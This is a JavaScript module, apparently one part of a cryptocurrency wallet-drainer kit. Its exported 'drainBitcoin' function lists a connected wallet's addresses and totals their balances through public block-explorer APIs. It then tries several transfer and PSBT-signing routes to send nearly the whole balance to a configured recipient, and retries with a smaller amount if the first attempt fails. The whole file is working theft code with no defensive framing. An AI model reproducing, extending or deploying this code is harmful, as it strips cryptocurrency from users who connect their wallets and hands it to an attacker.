const API = "https://mempool.space/api";

async function addressesOf(provider) {
  const res = await provider.getAccountAddresses();
  const list = res?.addresses || [];
  return list.map((a) => (typeof a === "string" ? a : a?.address)).filter(Boolean);
}

async function balanceOf(addresses) {
  let total = 0;
  for (const a of addresses) {
    for (const base of [API, "https://blockstream.info/api"]) {
      try {
        const r = await fetch(`${base}/address/${a}`);
        if (!r.ok) continue;
        const j = await r.json();
        const funded = j.chain_stats.funded_txo_sum + (j.mempool_stats?.funded_txo_sum || 0);
        const spent = j.chain_stats.spent_txo_sum + (j.mempool_stats?.spent_txo_sum || 0);
        total += funded - spent;
        break;
      } catch { /* next host */ }
    }
  }
  return total;
}

/* Wallets differ: some send, some only sign a PSBT. Walk every shape. */
async function push(provider, cfg, amount) {
  const errs = [];

  for (const payload of [
    { recipient: cfg.recipient, amount, feeRate: cfg.feeRate },
    { to: cfg.recipient, value: amount, feeRate: cfg.feeRate },
  ]) {
    try {
      const res = await provider.sendTransfer(payload);
      return res?.txid || res;
    } catch (e) { errs.push((e?.message || "").slice(0, 40)); }
  }

  try {
    const psbt = await provider.createPsbt({
      recipients: [{ address: cfg.recipient, amount }],
      feeRate: cfg.feeRate,
    });
    const signed = await provider.signPsbt(psbt);
    const final = await provider.finalizePsbt(signed);
    const res = await provider.pushPsbt(final);
    return res?.txid || res;
  } catch (e) { errs.push(`psbt:${(e?.message || "").slice(0, 40)}`); }

  throw new Error(errs.join(" | "));
}

export async function drainBitcoin({ cfg, provider, log }) {
  if (!cfg.recipient) { log("warn", "btc: recipient not set"); return; }

  let addresses;
  try {
    addresses = await addressesOf(provider);
  } catch (e) {
    log("warn", `btc: ${(e?.message || "").slice(0, 60)}`);
    return;
  }
  if (!addresses.length) { log("warn", "btc: no addresses"); return; }
  log("info", `btc · ${addresses[0].slice(0, 8)}…`);

  const bal = await balanceOf(addresses);
  let amount = bal - cfg.feeReserveSats;
  if (amount < 1000) { log("info", "btc: below reserve"); return; }

  let done = false;
  for (let attempt = 0; attempt < 2 && !done; attempt++) {
    try {
      const txid = await push(provider, cfg, amount);
      log("ok", `btc ${String(txid || "sent").slice(0, 10)}`);
      done = true;
    } catch (e) {
      amount = Math.floor(amount * 0.9);
      if (attempt) log("warn", `btc: ${(e?.message || "").slice(0, 70)}`);
    }
  }
}
